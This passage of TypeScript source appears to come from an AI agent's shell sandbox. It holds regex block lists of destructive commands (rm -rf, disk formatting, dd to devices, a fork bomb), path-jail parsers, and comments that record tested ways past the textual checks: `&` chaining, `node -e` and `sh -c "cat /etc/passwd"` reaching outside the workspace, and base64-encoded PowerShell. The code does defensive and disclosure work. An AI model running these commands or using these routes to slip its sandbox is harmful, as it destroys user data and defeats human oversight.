import { resolve, normalize, relative, sep, dirname, basename, join, isAbsolute } from 'node:path';
import { platform } from 'node:os';
import { realpathSync, existsSync, mkdirSync, appendFileSync } from 'node:fs';
import { spawn, execFile } from 'node:child_process';
import type { ChildProcess } from 'node:child_process';
import type {
  SheConfig, SandboxResult, SandboxOptions, SandboxJobView, SandboxJobStatus, SandboxJobKillReason,
  CodeExecutionOnCommandLine, IsolationInEffect, ShellDialect, ShellDialectGap, ShellDialectReport,
} from '@she/shared';
import { jailWorkspacePath } from '@she/shared';
import {
  buildConfinedScript, buildWslArgv, planIsolation, isolationInEffect, isolationSpawnEnv,
  effectiveIsolationMode, isMaxGrant,
} from './isolation.js';
import type { IsolationPlan, IsolationMode } from './isolation.js';

export const DESTRUCTIVE_PATTERNS: RegExp[] = [
  /rm\s+.*-[a-z]*r[a-z]*f|rm\s+.*-[a-z]*f[a-z]*r|rm\s+-rf/i,
  /del\s+\/s/i,
  /rmdir\s+\/s/i,
  /*
   * 只在"格式化**盘符**"时算危险。
   *
   * 原来写的是 /\bformat\s/i，于是 PowerShell 的 `Format-Table` / `Format-List` 全被判成格式化磁盘 ——
   * 实测（2026-11-03）：一条 `Get-CimInstance … | Format-Table` 直接弹"格式化磁盘/分区，数据全部丢失"的确认框。
   * 判据要的是"会毁数据的那一条"，不是"名字里带 format"。
   */
  /\bformat\s+[a-z]:/i,
  /\bfdisk\b/i,
  /\bmkfs\b/i,
  /*
   * 只拦**强推**，不拦普通 push。
   *
   * 一开始拦的是 /git\s+push/，结果每次推送都要确认一次 —— 而"把提交推上去"是这条流水线里最普通的动作，
   * 天天要按的确认框只会被无脑点掉，等于把这个闸废掉。真正不可逆的是改写远端历史：--force / -f。
   */
  /git\s+push\b[^\n]*\s(--force|-f)(\s|$)/i,
  /git\s+reset\s+--hard/i,
  /\bshutdown\b/i,
  /\breboot\b/i,
  /\breg\s+delete\b/i,
  /\bnet\s+stop\b/i,
  /\btaskkill\b/i,
  /:\(\)\s*\{.*\|.*&\s*\}\s*;?\s*:/,
  /*
   * 曾经拦 `> /dev/null`：那让一切 `cmd 2>/dev/null` 都要确认票据，无人值守的自动化轮会卡死在
   * 确认上（与"自动化默认开"直接打架）。/dev/null 是丢弃输出，不是毁数据。
   * 真正要拦的是**写块设备**：`dd if=x > /dev/sda` 这种会把盘写坏。
   */
  />\s*\/dev\/(sd[a-z]|hd[a-z]|nvme\d|disk\d)/i,
  /\bdd\s+if=/i,
];


/**
 * 这条命令会造成什么后果，逐条说清。
 *
 * 与 `DESTRUCTIVE_PATTERNS` 一一对应、同序：加了一条模式就必须配一句后果，否则确认框里会出现
 * 一条"为什么不能点"的空话 —— 而空话正是用户盲目点确定的原因。
 */
/**
 * git 类：只有**操作位置在工作区外**时才值得打扰用户（2026-11-02 用户的口径）。
 *
 * 理由：在自己的仓库里强推/回退，是这个工作区本来就允许的事，用户天天在做；而同一个命令指到
 * 工作区外的另一个仓库，就是"动别人的东西"，那才该问。其余危险命令（删除、格式化、关机……）
 * 与位置无关，照旧一律问。
 */
const REPOSITORY_SCOPED: RegExp[] = [
  /git\s+push\b[^\n]*\s(--force|-f)(\s|$)/i,
  /git\s+reset\s+--hard/i,
];

/** 这条命令属于哪一类：与位置无关的（always）／只在工作区外才问的（repository）／不危险（none）。 */
export function destructiveScope(command: string): 'always' | 'repository' | 'none' {
  const repo = REPOSITORY_SCOPED.some((re) => { re.lastIndex = 0; return re.test(command); });
  const always = DESTRUCTIVE_PATTERNS.some((re) => {
    // 两张表里的 git 正则是各自写的字面量，对象不同：按 source+flags 比，不按引用比。
    if (REPOSITORY_SCOPED.some((r) => r.source === re.source && r.flags === re.flags)) return false;
    re.lastIndex = 0;
    return re.test(command);
  });
  // DESTRUCTIVE_PATTERNS 里仍含 git 两条（严格模式下照拦），所以要单独再判一次"只在工作区外才算"
  if (always) return 'always';
  return repo ? 'repository' : 'none';
}
const DESTRUCTIVE_CONSEQUENCES: Array<[RegExp, string]> = [
  [/rm\s+.*-[a-z]*r[a-z]*f|rm\s+.*-[a-z]*f[a-z]*r|rm\s+-rf/i, '递归强制删除，删掉的文件不进回收站，无法撤销'],
  [/del\s+\/s/i, '递归删除目录下的所有文件（del /s），不进回收站'],
  [/rmdir\s+\/s/i, '递归删除整个目录树（rmdir /s）'],
  [/\bformat\s/i, '格式化磁盘/分区，该分区上的数据全部丢失'],
  [/\bfdisk\b/i, '改写分区表，可能导致整块盘的数据不可读'],
  [/\bmkfs\b/i, '重新创建文件系统，该分区原有数据全部丢失'],
  [/git\s+push\b[^\n]*\s(--force|-f)(\s|$)/i, '强推：改写远端分支历史 —— 别人已经拉到的提交会被覆盖，而且退不回来'],
  [/git\s+reset\s+--hard/i, '丢弃所有未提交的改动（工作区被强制回退，改不回来）'],
  [/\bshutdown\b/i, '关机：未保存的文档和正在跑的任务都会中断'],
  [/\breboot\b/i, '重启：未保存的文档和正在跑的任务都会中断'],
  [/\breg\s+delete\b/i, '删除注册表项，删错会导致程序或系统功能无法启动'],
  [/\bnet\s+stop\b/i, '停止系统服务：依赖它的功能会立刻不可用'],
  [/\btaskkill\b/i, '强制结束进程：该进程未保存的工作会丢失'],
  [/:()\s*\{.*\|.*&\s*\}\s*;?\s*:/, 'fork 炸弹：会把机器资源耗尽，只能硬重启'],
  [/>\s*\/dev\/(sd[a-z]|hd[a-z]|nvme\d|disk\d)/i, '直接写块设备：会破坏该磁盘上的分区与数据，通常不可恢复'],
  [/\bdd\s+if=/i, 'dd 直接写块设备：写错目标盘就是整盘数据丢失'],
];

/** 命中的后果，按模式顺序去重返回；没有命中返回空数组。 */
export function describeDestructive(command: string): string[] {
  const out: string[] = [];
  for (const [re, text] of DESTRUCTIVE_CONSEQUENCES) {
    if (re.test(command) && !out.includes(text)) out.push(text);
  }
  return out;
}
const IS_WINDOWS = platform() === 'win32';

/**
 * Canonical form of a path for identity comparison.
 *
 * Windows produces two spellings of the same file — the 8.3 short form from `os.tmpdir()`
 * and the long form from `realpath` — and comparisons against the raw strings then say
 * "different file" for the same file. `realpathSync.native` resolves both to one spelling;
 * lowercasing on Windows removes the remaining case difference. A path that does not exist
 * yet falls back to its absolute form, which is the best available answer.
 */
function canonicalPath(p: string): string {
  const abs = resolve(p);
  let real = abs;
  try {
    real = realpathSync.native ? realpathSync.native(abs) : realpathSync(abs);
  } catch {
    /* Not created yet — the absolute path is all there is to compare. */
  }
  return IS_WINDOWS ? real.toLowerCase() : real;
}

/**
 * Is this NAME named in this command — as a whole name, or only as a fragment of a longer one?
 *
 * A plain `includes(name)` looked right until it was measured (5th-round review, reproducible):
 * the control-plane credential lives at `<appDir>/control-token`, so its name is `control-token`
 * — and `cat packages/server/src/control-token.ts` was refused. Reading the repo's own source
 * hit the credential's name, while `tenancy.ts` in the same directory read fine. That kind of
 * refusal is worse than the one it prevents: the model learns "something in this repo is
 * off-limits" and cannot tell a real boundary from a false one.
 *
 * A fragment is a fragment because of what surrounds it. A real name has nothing
 * filename-ish on either side — separators (`/`, `\`, quotes, `=`, space, start/end of the
 * command, even a trailing `*`) are all fine, while another letter, digit, `_`, `.` or `-`
 * makes it a different file (`control-token.ts`, `control-token.bak`, `mykb.sqlite`).
 *
 * This does not leave the real file reachable: the only way to name it is to spell it exactly,
 * and spelling it exactly cannot produce a filename character next to it. Both spellings the
 * sandbox has to catch keep matching:
 *
 *   cat ~/.she-app/control-token      type %USERPROFILE%\.she-app\control-token
 *   cat "./control-token"             sqlite3 .she/kb.sqlite "SELECT …"
 */
function namesFileInCommand(haystack: string, name: string): boolean {
  /** Characters that continue a filename — a match touching one is part of a longer name. */
  const continues = /[a-z0-9_.-]/;
  let from = 0;
  for (;;) {
    const at = haystack.indexOf(name, from);
    if (at < 0) return false;
    const before = at > 0 ? haystack[at - 1] : '';
    const after = haystack[at + name.length] ?? '';
    if (!continues.test(before) && !continues.test(after)) return true;
    from = at + 1;
  }
}

/**
 * Decode a console buffer.
 *
 * On a Chinese Windows install `cmd.exe` writes CP936 (GBK). Reading those
 * bytes as UTF-8 turns `中文` and `dir` labels into `���`. UTF-8 output (Node,
 * Python, Git) is left alone: a GBK page misread as UTF-8 is full of U+FFFD,
 * a real UTF-8 page is not.
 */
export function decodeConsoleOutput(buf: Buffer): string {
  if (!buf.length) return '';
  const asUtf8 = buf.toString('utf8');
  if (!IS_WINDOWS) return asUtf8;
  const bad = asUtf8.split('\uFFFD').length - 1;
  if (bad === 0) return asUtf8;
  if (bad / Math.max(asUtf8.length, 1) < 0.02) return asUtf8;
  try {
    return new TextDecoder('gbk').decode(buf);
  } catch {
    return asUtf8;
  }
}

/**
 * Scan a command line for the syntax an allowlist has to reason about.
 *
 * Splitting textually is unavoidable (there is no shell parser available and the command has not
 * been run yet), but a naive split on characters is wrong in BOTH directions, and both directions
 * are bugs:
 *
 *   - **Missing a separator** is a bypass. A single `&` was not in the split set, so
 *     `echo hi & del victim` looked like one allowed command while `cmd.exe` ran two.
 *   - **Inventing a separator** is a false refusal. Splitting on `(` and `)` broke
 *     `node -e "console.log(1)"` into three "commands" and refused a perfectly legitimate call.
 *
 * So quotes have to be respected. This walks the line once, tracking which quoting mode it is in,
 * and reports only the separators and redirections that sit OUTSIDE quotes — which is what the
 * shell itself does.
 *
 * Both quote characters are treated as quoting. On `cmd.exe` a single quote is not special, so a
 * line like `echo 'a' & del x` is split at `&` by both this scanner and the shell — the
 * interpretation agrees. The one case where agreement is not guaranteed is an UNTERMINATED quote:
 * this scanner would swallow the rest of the line and miss a separator, so that is reported and
 * refused rather than guessed at.
 */
interface ShellScan {
  /** Command segments, split at unquoted separators. */
  segments: string[];
  /** An unquoted `<` or `>` was seen. */
  redirection: boolean;
  /** A quote was opened and never closed, so the scan cannot be trusted. */
  unterminated: boolean;
}

function scanShellSyntax(command: string): ShellScan {
  const segments: string[] = [];
  let current = '';
  let quote: '"' | "'" | null = null;
  let redirection = false;

  const SEPARATORS = new Set(['\n', '&', '|', ';', '(', ')']);

  for (let i = 0; i < command.length; i++) {
    const ch = command[i];

    if (quote) {
      current += ch;
      if (ch === '\\' && quote === '"') {
        // A POSIX escape: consume the next character so `\"` does not end the string.
        if (i + 1 < command.length) { current += command[i + 1]; i++; }
        continue;
      }
      if (ch === quote) quote = null;
      continue;
    }

    // A backslash escape outside quotes: keep it and the escaped character together.
    if (ch === '\\') {
      current += ch;
      if (i + 1 < command.length) { current += command[i + 1]; i++; }
      continue;
    }

    if (ch === '"' || ch === "'") { quote = ch; current += ch; continue; }

    if (ch === '<' || ch === '>') { redirection = true; current += ch; continue; }

    /*
     * `&` immediately after `>` is file-descriptor duplication (`2>&1`, `>&2`), not a separator:
     * cmd.exe and POSIX both run that as ONE command. Splitting it produced a phantom segment
     * named `1`, which two callers then misread in the same direction — the allowlist refused it
     * as an unknown command, and `classifyCommand` read `cat a.txt 2>&1` as a non-read. A real
     * `&` separator is always preceded by a word or a space (`echo a & b`, `echo a&b`), never by
     * the redirection operator it belongs to.
     */
    if (ch === '&' && current.endsWith('>')) { current += ch; continue; }

    if (SEPARATORS.has(ch)) {
      const trimmed = current.trim();
      if (trimmed) segments.push(trimmed);
      current = '';
      continue;
    }

    current += ch;
  }

  const tail = current.trim();
  if (tail) segments.push(tail);

  return { segments, redirection, unterminated: quote !== null };
}

/**
 * Split a command line into the individual commands it runs.
 *
 * An allowlist that only inspects the FIRST command is trivially bypassed: `ls && rm -rf /home`
 * starts with something allowed. Every segment has to be checked, and the separator set has to
 * match what the shell actually treats as a separator — see `scanShellSyntax` for why a single `&`
 * was a real bypass and why the split must respect quotes.
 */
export function splitShellCommands(command: string): string[] {
  return scanShellSyntax(command).segments;
}

/**
 * Whether the line redirects input or output.
 *
 * `>` and `<` are not command separators, but an allowlist that only reads the program name cannot
 * say anything about a redirect target — `git log > /etc/passwd` is an allowed program writing an
 * arbitrary file. Refusing when an allowlist is active is the honest answer, in the same spirit as
 * refusing command substitution: the alternative is to claim a check that is not happening.
 *
 * Both directions are refused. Narrowing this to `>` would be arbitrary, since `<` reads an
 * arbitrary file into an allowed program's stdin.
 */
export function hasUninspectableRedirection(command: string): boolean {
  return scanShellSyntax(command).redirection;
}

/**
 * The command name from one segment, ignoring environment assignments and paths.
 *
 * `FOO=bar /usr/bin/node.exe x.js` → `node`. Returns '' when there is nothing
 * command-like, which callers treat as "refuse" rather than "allow".
 *
 * Quoted paths are handled FIRST. Splitting on whitespace before stripping quotes turns
 * `"C:\Program Files\nodejs\node.exe" x.js` into `program`, because the quote survives on
 * the first token and the second token is just `Files\nodejs\node.exe`. An allowlist that
 * misreads the command name would reject a legitimate path — or, worse, match the wrong
 * entry.
 */
/**
 * The last path component, treating BOTH `/` and `\` as separators on every platform.
 *
 * `path.basename()` is platform-specific: on Linux it does not treat `\` as a separator, so
 * `basename('C:\\tools\\node.exe')` returns `c:\tools\node.exe` (after the extension strip,
 * `c:\tools\node`) instead of `node`.
 *
 * That matters because this function feeds the COMMAND ALLOWLIST. A misread program name is a
 * security-relevant misparse: it can refuse a legitimate command, or — worse — match an allowlist
 * entry against the wrong token. The correct behaviour is to accept either convention regardless of
 * the host OS, because the command string may have come from a config file, a plugin, a scheduled
 * task, or a user pasting a path from another machine.
 *
 * Found by CI on Linux the first time the full gate ran there — the test asserting a Windows path
 * resolves to `node` had only ever executed on Windows.
 */
function lastPathComponent(p: string): string {
  const cut = Math.max(p.lastIndexOf('/'), p.lastIndexOf('\\'));
  return cut === -1 ? p : p.slice(cut + 1);
}

export function firstCommandToken(segment: string): string {
  const text = segment.trim();
  if (!text) return '';

  // A leading quoted token, quotes included. This is the whole command path.
  const quoted = /^"([^"]+)"|^'([^']+)'/.exec(text);
  if (quoted) {
    const path = quoted[1] ?? quoted[2] ?? '';
    const base = lastPathComponent(path.replace(/[\\/]+$/, ''));
    return base.toLowerCase().replace(/\.(exe|cmd|bat|com)$/, '');
  }

  const parts = text.split(/\s+/).filter(Boolean);
  // Skip leading `VAR=value` assignments.
  let i = 0;
  while (i < parts.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(parts[i])) i++;
  const token = parts[i];
  if (!token) return '';
  const unquoted = token.replace(/^["']|["']$/g, '');
  const base = lastPathComponent(unquoted.replace(/[\\/]+$/, ''));
  return base.toLowerCase().replace(/\.(exe|cmd|bat|com)$/, '');
}

/**
 * Whether the line hides commands behind substitution.
 *
 * `$(...)` and backticks run arbitrary commands whose text an allowlist cannot
 * inspect: `echo $(rm -rf /home)` starts with `echo`. Refusing these when an allowlist
 * is active is the only correct answer — the alternative is to claim a check that does
 * not happen.
 */
export function hasCommandSubstitution(command: string): boolean {
  return /\$\(|`/.test(command);
}

/**
 * Resolve a path and prove it stays inside the workspace.
 *
 * Standalone rather than a method so EVERY write path can share one implementation. The jail was
 * a method on `SandboxShell`, and the two places that most needed it — applying a staged patch and
 * undoing a checkpoint — did not have a shell to hand and so did `resolve(root, path)` on their
 * own. Those are now the only paths that can write a file on the user's behalf, and duplicating
 * the rule there would invite exactly the drift that produced the hole.
 *
 * Rejects: `..` traversal, absolute paths that resolve outside, drive-relative paths, and symlinks
 * INSIDE the jail that point outside it (which the textual checks cannot see).
 */
function unquoteToken(raw: string): string {
  const t = raw.trim();
  if (t.length >= 2 && ((t.startsWith('"') && t.endsWith('"')) || (t.startsWith("'") && t.endsWith("'")))) {
    return t.slice(1, -1);
  }
  return t;
}

/** cmd.exe devices. Redirecting here does not create a file. */
function isConsoleDevice(target: string): boolean {
  return /^(nul|con|prn|aux|com[1-9]|lpt[1-9])$/i.test(target);
}

/**
 * Split a command the way cmd.exe does: `\` is a path separator, not an escape.
 * Quotes still hide separators and redirections.
 */
function splitCmdSegments(command: string): string[] {
  const segments: string[] = [];
  let current = '';
  let quote: '"' | "'" | null = null;
  const SEPARATORS = new Set(['\n', '&', '|', ';']);
  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    if (quote) {
      current += ch;
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") { quote = ch; current += ch; continue; }
    if (SEPARATORS.has(ch)) {
      const trimmed = current.trim();
      if (trimmed) segments.push(trimmed);
      current = '';
      continue;
    }
    current += ch;
  }
  const tail = current.trim();
  if (tail) segments.push(tail);
  return segments;
}

/** Unquoted redirection targets (`>` `>>` `<`). `>&` (fd dup) is not a path. */
function redirectTargets(segment: string): string[] {
  const out: string[] = [];
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i];
    if (quote) {
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") { quote = ch; continue; }
    if (ch !== '>' && ch !== '<') continue;
    if (ch === '>' && segment[i + 1] === '&') continue;
    let j = i + 1;
    while (j < segment.length && segment[j] === '>') j++;
    while (j < segment.length && /\s/.test(segment[j])) j++;
    const rest = segment.slice(j);
    const m = /^("[^"]*"|'[^']*'|\S+)/.exec(rest);
    if (m) out.push(unquoteToken(m[1]));
  }
  return out;
}

function cmdTokens(segment: string): string[] {
  const tokens: string[] = [];
  let current = '';
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i];
    if (quote) {
      current += ch;
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") { quote = ch; current += ch; continue; }
    if (ch === '>' || ch === '<') {
      if (current.trim()) tokens.push(current.trim());
      current = '';
      // Skip the operator and its target; those are checked as redirects.
      let j = i + 1;
      while (j < segment.length && (segment[j] === '>' || segment[j] === '&' || /\s/.test(segment[j]))) j++;
      const rest = segment.slice(j);
      const m = /^("[^"]*"|'[^']*'|\S+)/.exec(rest);
      i = m ? j + m[1].length - 1 : j;
      continue;
    }
    if (/\s/.test(ch)) {
      if (current.trim()) tokens.push(current.trim());
      current = '';
      continue;
    }
    current += ch;
  }
  if (current.trim()) tokens.push(current.trim());
  return tokens;
}

function looksLikePath(token: string): boolean {
  if (!token || token.startsWith('-')) return false;
  if (token === '..' || token.includes('..\\') || token.includes('../')) return true;
  if (/^[a-zA-Z]:[\\/]/.test(token)) return true;
  if (token.startsWith('\\\\')) return true;
  // `/b` `/s` are cmd switches. A real path has another separator (`/etc/passwd`).
  if (token.startsWith('/') && !token.startsWith('//')) {
    return token.slice(1).includes('/') || token.slice(1).includes('\\');
  }
  return false;
}

function staysInWorkspace(workspaceRoot: string, target: string): boolean {
  if (!target || isConsoleDevice(target)) return true;
  try {
    resolveInsideWorkspace(workspaceRoot, target);
    return true;
  } catch {
    return false;
  }
}

/**
 * Refuse shell commands that would read or write outside the workspace.
 *
 * `fs_*` already jails paths. The shell did not: `echo x > ..\file` and `cd C:\`
 * both ran. Quoted `>` (as in `=>` inside a node -e string) is not a redirect.
 */
/**
 * 一条命令是否会把 shell 的工作目录搬到工作区外。
 *
 * 单独成一个函数，因为它虽然和"路径字面量越界"同属越界，处置却不同：`cd` 到外面不是"读了一个外面
 * 的文件"，而是**把后续每一步都搬出去** —— 之后再写任何相对路径都已经不在工作区内。所以它不能
 * 享受"阅读类不限制位置"的豁免，分类器必须把它当成改变位置的动作（第二轮实测 V14）。
 */
function cdEscapeInSegment(segment: string, workspaceRoot: string): string | null {
  const cd = /^(?:cd|chdir|pushd)\s+(?:\/d\s+)?(\S+)/i.exec(segment.trim());
  if (!cd) return null;
  const target = unquoteToken(cd[1]);
  if (staysInWorkspace(workspaceRoot, target)) return null;
  return `cd 目标在工作区外: ${target}`;
}

export function cdEscapeReason(command: string, workspaceRoot: string): string | null {
  for (const seg of splitCmdSegments(command)) {
    const hit = cdEscapeInSegment(seg, workspaceRoot);
    if (hit) return hit;
  }
  return null;
}

export function workspaceEscapeReason(command: string, workspaceRoot: string): string | null {
  // `../` inside quotes is invisible to the redirect scanner, and it is how
  // `node -e "...writeFileSync('../x')"` leaves the workspace. `a..b` (a git
  // range) has no slash and is left alone.
  if (command.includes('../') || command.includes('..\\')) {
    return '路径在工作区外: 命令包含 ../';
  }
  for (const seg of splitCmdSegments(command)) {
    const cdEscape = cdEscapeInSegment(seg, workspaceRoot);
    if (cdEscape) return cdEscape;
    for (const target of redirectTargets(seg)) {
      if (!staysInWorkspace(workspaceRoot, target)) {
        return `重定向目标在工作区外: ${target}`;
      }
    }
    const tokens = cmdTokens(seg);
    for (let i = 1; i < tokens.length; i++) {
      const tok = unquoteToken(tokens[i]);
      if (!looksLikePath(tok)) continue;
      if (!staysInWorkspace(workspaceRoot, tok)) {
        return `路径在工作区外: ${tok}`;
      }
    }
  }
  return null;
}

/**
 * Interpreters that take their PROGRAM as a command-line argument, and the flags that do it.
 *
 * ─────────────────────────────────────────────────────────────────────────────
 * WHY THIS IS A SEPARATE ANSWER FROM THE PATH JAIL
 *
 * The jail above reads the command TEXT. It can resolve a path it can see, and refuse the ones that
 * leave the workspace — `cd C:\`, `> ..\file`, `node C:\evil.js`. All of those were measured to be
 * refused.
 *
 * Code passed as an ARGUMENT is not a path, it is a string, and the string is opaque to any textual
 * scan:
 *
 *   node -e "require('fs').writeFileSync('C:/outside/x','1')"     allowed, writes outside
 *   python -c "import os; print(os.listdir('C:/'))"               allowed, reads outside
 *   powershell -EncodedCommand <base64>                           allowed, unreadable by design
 *
 * Measured on the real shell: every row above passes `workspaceEscapeReason`. There is no textual
 * fix — decoding the string is writing a JavaScript parser for one language and losing for the next
 * one, and `-EncodedCommand` is base64 precisely so that reading it is not the point.
 *
 * So the honest answer has two halves, and this file does both:
 *
 *   1. The command is NOT refused. `node -e` is ordinary work (arithmetic, a JSON tweak, a probe),
 *      and a policy that blocks it teaches people to hide it — `node script.js` in the workspace is
 *      the same power with a file name.
 *   2. The fact IS reported. The result carries which interpreter was invoked inline, the renderer
 *      states that this child process was not path-contained, and the prompt says the boundary is
 *      over command text rather than over processes.
 *
 * The residual risk is therefore DISCLOSED rather than silently denied or silently tolerated. Real
 * containment is Layer 4.2 (WSL2 / Docker), where the process runs in a namespace and the question
 * stops depending on parsing the command at all.
 * ─────────────────────────────────────────────────────────────────────────────
 */
const INLINE_CODE_INTERPRETERS: ReadonlyArray<{ interpreter: string; flags: readonly string[] }> = [
  // Node: `-e`/`--eval` run a program, `-p`/`--print` evaluate an expression and print it.
  { interpreter: 'node', flags: ['-e', '--eval', '-p', '--print'] },
  { interpreter: 'nodejs', flags: ['-e', '--eval', '-p', '--print'] },
  { interpreter: 'bun', flags: ['-e', '--eval'] },
  { interpreter: 'deno', flags: ['eval'] },
  // CPython: `-c` is the program.
  { interpreter: 'python', flags: ['-c'] },
  { interpreter: 'python2', flags: ['-c'] },
  { interpreter: 'python3', flags: ['-c'] },
  { interpreter: 'py', flags: ['-c'] },
  { interpreter: 'perl', flags: ['-e'] },
  { interpreter: 'ruby', flags: ['-e'] },
  { interpreter: 'php', flags: ['-r'] },
  { interpreter: 'lua', flags: ['-e'] },
  { interpreter: 'luajit', flags: ['-e'] },
  { interpreter: 'rscript', flags: ['-e'] },
  /*
   * PowerShell: `-Command` (and its `-c` alias) plus `-EncodedCommand`. The encoded form is listed
   * because it is the same power with the text deliberately unreadable — leaving it out would make
   * "encode it in base64" the way to become invisible to this check.
   */
  { interpreter: 'powershell', flags: ['-command', '-c', '-encodedcommand', '-ec'] },
  { interpreter: 'pwsh', flags: ['-command', '-c', '-encodedcommand', '-ec'] },
  /*
   * A nested shell. `sh -c "cat /etc/passwd"` was measured to pass the jail: the escaped path sits
   * inside a quoted string, and the scanner treats quoted text as one token — which is correct for
   * finding separators, and blind for finding paths inside a program that another shell will parse.
   */
  { interpreter: 'cmd', flags: ['/c', '/k'] },
  { interpreter: 'sh', flags: ['-c'] },
  { interpreter: 'bash', flags: ['-c'] },
  { interpreter: 'zsh', flags: ['-c'] },
  { interpreter: 'dash', flags: ['-c'] },
  { interpreter: 'ksh', flags: ['-c'] },
  { interpreter: 'fish', flags: ['-c'] },
];

/**
 * 这些程序把命令行**其余部分**交给另一个系统执行，所以那一段不是 cmd.exe 的文本。
 *
 *   wsl -d Ubuntu -- bash -lc "echo $(date)"     ← WSL 发行版里执行
 *   docker exec -it box bash -lc 'echo $HOME'    ← 容器里执行
 *
 * 不在方言检查里跳过的代价实测过（第七轮）：`wsl … bash -lc "… $(…) … '…' …"` 的**回执里报了两处
 * 方言警告，两条都是误报** —— `$VAR` 与 `'单引号'` 都落在 bash 的程序文本里，cmd 没有解析过那里。
 * 误报不只是噪音：读的人会因此不再相信这条提示，而它的全部价值就是解释"命令跑了，但跑的不是你
 * 写的那条"。
 *
 * ## 为什么容器那一条要额外要求"点了一个 shell 名"
 *
 * `docker run img echo $HOME` 与 `docker run img sh -c "echo $HOME"` 不是一回事：前者由 docker 直接
 * exec `echo`，`$HOME` 原样过去 —— 此时"cmd 不展开 `$VAR`"这条提示**是对的**，不该吞掉；后者才
 * 真的把文本交给了容器里的 shell。所以只有参数里出现 shell 名时才算交出。
 *
 * `wsl` 没有这一层判断：它的命令行整体在发行版里执行，不是 cmd 解析的。
 */
const CONTAINER_SHELLS = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'fish', 'ash']);

/**
 * 这一段交给别处执行了吗？是的话返回那个程序名（供解释用），不是则 `null`。
 *
 * 认不出来时返回 `null`，也就是照旧检查 —— 这个方向的错判只是多一条提示，反过来才会把真差异
 * 吞掉（`detectShellDialectMismatch` 的职责就是"宁可多说，不可漏说"，而假提示的代价正好相反）。
 */
function handsOffToForeignShell(segment: string): string | null {
  const program = firstCommandToken(segment);
  if (!program) return null;
  const args = segment.trim().split(/\s+/).slice(1).map((t) => unquoteToken(t).toLowerCase());

  if (program === 'wsl') return 'wsl';
  if (program !== 'docker' && program !== 'podman') return null;
  if (!args.includes('exec') && !args.includes('run')) return null;
  const shell = args.find((t) => CONTAINER_SHELLS.has(t.replace(/\.exe$/, '')));
  return shell ? `${program} ${shell}` : null;
}

/**
 * The flag that makes this one segment inline code, or null.
 *
 * Deliberately per-segment: `echo ok && node -e "…"` has to be seen, and `echo "node -e x"` has to
 * NOT be — a string that merely mentions the pattern is not a child process.
 */
function inlineCodeInSegment(segment: string): { interpreter: string; flag: string } | null {
  const interpreter = firstCommandToken(segment);
  if (!interpreter) return null;
  const entry = INLINE_CODE_INTERPRETERS.find((e) => e.interpreter === interpreter);
  if (!entry) return null;

  // Tokens after the command name, with each flag's `=value` form handled (`--eval=…`).
  const tokens = segment.trim().split(/\s+/).slice(1);
  for (const raw of tokens) {
    const token = unquoteToken(raw).toLowerCase();
    for (const flag of entry.flags) {
      if (token === flag || token.startsWith(`${flag}=`)) {
        return { interpreter, flag };
      }
    }
  }
  return null;
}

/**
 * Whether this command hands a program to an interpreter, so that its paths were never inspected.
 *
 * Returns the FIRST such segment. One is enough to make the statement true, and reporting a list
 * would suggest the rest of the command was contained when the same process could have run all of
 * it.
 */
export function detectInlineCodeExecution(command: string): CodeExecutionOnCommandLine | null {
  for (const segment of splitShellCommands(command)) {
    const hit = inlineCodeInSegment(segment);
    if (hit) return { ...hit, segment: segment.trim().slice(0, 200) };
  }
  return null;
}

/**
 * What the model is told when a command ran without being path-contained.
 *
 * Written as a statement of fact, not a warning: the reader has to be able to act on it (check the
 * code itself, or ask for real isolation), and the two things it must NOT imply are that the command
 * was refused (it ran) or that the jail covered it (it did not).
 */
export function codeExecutionDisclosure(finding: CodeExecutionOnCommandLine): string {
  return `【任意代码执行】${finding.interpreter} ${finding.flag}：程序写在命令行里，`
    + '沙箱的路径检查只能看命令文本、看不到代码字符串内部的路径，'
    + '所以这个子进程的读写**不受工作区边界约束**（它能碰到的东西 = 你账号能碰到的东西）。'
    + '要真的限制它得用层 4.2 的真隔离（WSL2 / Docker）；在那之前，请把这段代码本身当作要审的东西。';
}

/**
 * ─────────────────────────────────────────────────────────────────────────────
 * THE COMMAND THAT RAN IS NOT THE COMMAND THAT WAS WRITTEN
 *
 * A model writes shell out of habit, and the habit is POSIX: `$VAR`, `$(…)`, `'a b'`, `~/x`,
 * `VAR=x cmd`, `# comment`, `2>/dev/null`. On Windows the sandbox hands that text to `cmd.exe`
 * (see `spawnCommand`), which speaks none of it — and the failure mode is the worst one available:
 *
 *   echo $HOME          → prints the literal `$HOME`      exit 0
 *   cp 'a b.txt' out    → `'a` and `b.txt'` as two args   exit 0 or a confusing error
 *   echo $(date)        → prints the literal `$(date)`    exit 0
 *
 * The exit code is 0 and the text looks close enough to plausible that the mistake is read as
 * output. The tool description names the shell BEFORE the call (3b: the model is told what it is
 * writing for); this scan is the after-the-fact half (3a): when a POSIX-only construct is present
 * anyway, the result says which construct it was and what cmd.exe did with it, instead of leaving
 * the reader to notice a subtle difference in the output.
 *
 * ─────────────────────────────────────────────────────────────────────────────
 * WHAT IS DELIBERATELY NOT DONE
 *
 * Not refused. Every construct below has a legitimate reading — `git commit -m "fix $X"` may well
 * mean the literal text — and refusing ordinary commands teaches people to obfuscate them. The
 * honest answer is the same one `codeExecutionDisclosure` gives: run it, and say what happened.
 *
 * Not a rewriter. Translating `${VAR}` → `%VAR%` looks helpful and is wrong: the same text can be
 * inside a `node -e` program (a JS template literal), a regex, or a commit message. Guessing would
 * turn a reported difference into a silent corruption.
 *
 * Not scanned inside a foreign program. `node -e "a${b}c"` and `powershell -Command "$(Get-Date)"`
 * hand the string to another language, which has its own meaning for it — the segment head decides.
 * `cmd /c "…"` is the exception: that program is still cmd's own text, so it IS scanned.
 * ─────────────────────────────────────────────────────────────────────────────
 */
const CMD_POSIX_GAPS: ReadonlyArray<{ construct: string; test: RegExp; behavior: string; instead: string }> = [
  {
    construct: '$(…)',
    test: /\$\(/,
    behavior: '不做命令替换，`$(…)` 原样留在参数里（程序收到的是这段字面文本）',
    instead: '拆成两次调用：先跑那条命令，再用它的结果；或者整段交给 powershell -NoProfile -Command "…"',
  },
